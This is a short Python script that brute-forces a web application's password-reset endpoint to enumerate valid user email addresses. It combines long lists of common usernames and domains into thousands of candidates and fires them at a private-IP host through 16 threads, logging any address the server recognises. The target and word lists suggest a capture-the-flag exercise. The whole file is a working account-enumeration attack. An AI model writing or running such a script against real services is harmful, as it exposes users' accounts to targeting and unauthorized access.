import json,urllib.request,sys,time
from concurrent.futures import ThreadPoolExecutor
B='http://10.100.0.36:30008'
locals_="""admin administrator root su sysadmin webmaster postmaster hostmaster noreply no-reply donotreply system mail mailer daemon
www api service bot team office company corp biz shop store support helpdesk info contact hello hi me my you user user1 user01 users
guest visitor test test1 testing tester demo demo1 sample example free trial premium premiumuser pro paid vip gold silver plus basic
customer client boss ceo cfo coo cto vp director manager supervisor clerk assistant secretary gm owner founder staff employee worker
intern accountant accounting accounts finance tax acct payable receivable ap ar billing invoice invoicer invoices sales marketing hr it
dev developer devops ops engineer alice bob carol dave eve frank john jane jim jack mary mike kevin david sarah tom jerry peter paul
sam max leo anna emma lisa amy ming xiaoming xiao-ming xiao.ming mingming hsiaoming siaoming shiaoming xming wang chen lin zhang li liu
huang wu tsai hsu cheng kuo yang chang kao hao wangxiaoming chenxiaoming linxiaoming laoban kpi shachu hacker flag ctf a b c x y z
aa abc qwe asd foo bar baz 1 2 123 abc123""".split()
doms="""invoicer.tw invoicer.com.tw invoicer.net.tw invoicer.org.tw invoicer.idv.tw invoicer.com invoicer.io invoicer.net invoicer.org
invoicer.dev invoicer.app invoicer.local invoicer.co invoicer.me invoicer.xyz invoicer.site invoicer.cloud invoicer.systems invoicer.biz
invoice.tw invoice.com.tw invoice.com invoices.com einvoice.tw einvoice.com.tw fapiao.tw fapiao.com
example.com example.org example.net example.tw example.com.tw test.com test.tw test.local t.local localhost local lan internal
company.com company.tw company.com.tw corp.com corp.tw acme.com acme.tw acme.com.tw abc.com.tw taiwan.com taiwan.tw tw.com
gmail.com googlemail.com outlook.com hotmail.com yahoo.com yahoo.com.tw msn.com qq.com 163.com mail.com email.com
goldenshield.tw goldenshield.com golden-shield.tw gs.tw ctf.tw ctf.com challenge.tw shachu.tw kpi.tw pdf.tw demo.tw free.tw
premium.tw vip.tw boss.tw mycompany.com yourcompany.com thecompany.com""".split()
cands=[f'{l}@{d}' for d in doms for l in locals_]
print('candidates',len(cands),flush=True)
def ex(e):
    r=urllib.request.Request(B+'/auth/request-reset',json.dumps({'email':e}).encode(),{'Content-Type':'application/json'})
    for _ in range(3):
        try:
            b=urllib.request.urlopen(r,timeout=20).read().decode()
            return e,('null' not in b)
        except urllib.error.HTTPError as he: return e,('CODE%d'%he.code)
        except Exception: time.sleep(2)
    return e,'DEAD'
hits=[];cnt=[0];t0=time.time()
def work(e):
    em,res=ex(e); cnt[0]+=1
    if cnt[0]%1000==0: print(' ..',cnt[0],'%.0fs'%(time.time()-t0),flush=True)
    if res is True or isinstance(res,str): print('HIT/ANOM',em,res,flush=True); hits.append((em,res))
with ThreadPoolExecutor(max_workers=16) as ex2: list(ex2.map(work,cands))
print('DONE',cnt[0],'hits',hits,flush=True)
